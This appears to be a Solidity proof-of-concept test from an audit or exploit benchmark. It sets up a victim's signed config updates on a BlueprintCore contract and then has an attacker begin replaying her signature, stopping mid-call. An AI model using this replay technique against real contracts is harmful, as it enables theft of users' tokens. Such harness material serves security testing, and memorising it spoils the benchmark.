// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;

import "./ExhibitHarness.sol";
import "../src/BlueprintCore.sol";

contract Exploit_112_L07_r1 is ExhibitHarness {
    address internal alice;
    address internal bob;
    bytes32 internal reqID;

    function exploit() internal override {
        alice = vm.addr(0xA11CE);
        bob = address(0xB0B);

        _setupPayments();

        _victim(alice);
        _attacker(bob);
        _protocol(address(blueprint));
        _measureToken(address(mockToken));

        _impact("token_decimals", 18);
        _impact("cond_victim_signature", 1);

        reqID = _createAgent();
        _workerProof("proof1");
        _doUpdatesAndReplay();
    }

    function _setupPayments() private {
        blueprint.addPaymentAddress(address(mockToken));
        blueprint.setCreateAgentTokenCost(address(mockToken), 0);
        blueprint.setUpdateCreateAgentTokenCost(address(mockToken), 100);

        mockToken.mint(alice, 1000);
        vm.prank(alice);
        mockToken.approve(address(blueprint), 1000);
    }

    function _createAgent() private returns (bytes32) {
        vm.prank(alice);
        return blueprint.createAgentWithToken(
            projectId, "proposal", workerAddress, "server", address(mockToken)
        );
    }

    function _workerProof(string memory proof) private {
        vm.prank(workerAddress);
        blueprint.submitProofOfDeployment(projectId, reqID, proof);
    }

    function _aliceUpdate(string memory cfg, bytes memory sig) private {
        vm.prank(alice);
        blueprint.updateWorkerDeploymentConfigWithSig(
            address(mockToken), projectId, reqID, cfg, sig
        );
    }

    function _doUpdatesAndReplay() private {
        string memory cfg1 = "config1";
        (bytes memory sig1, ) = generateSignature(projectId, cfg1, "app.crestal.network");
        _aliceUpdate(cfg1, sig1);

        _workerProof("proof2");

        string memory cfg2 = "config2";
        (bytes memory sig2, ) = generateSignature(projectId, cfg2, "app.crestal.network");
        _aliceUpdate(cfg2, sig2);

        _workerProof("proof3");
        _assertGeneratedProof();

        uint256 beforeBal = mockToken.balanceOf(alice);

        vm.prank(bob);
        blueprint.updateWorkerDe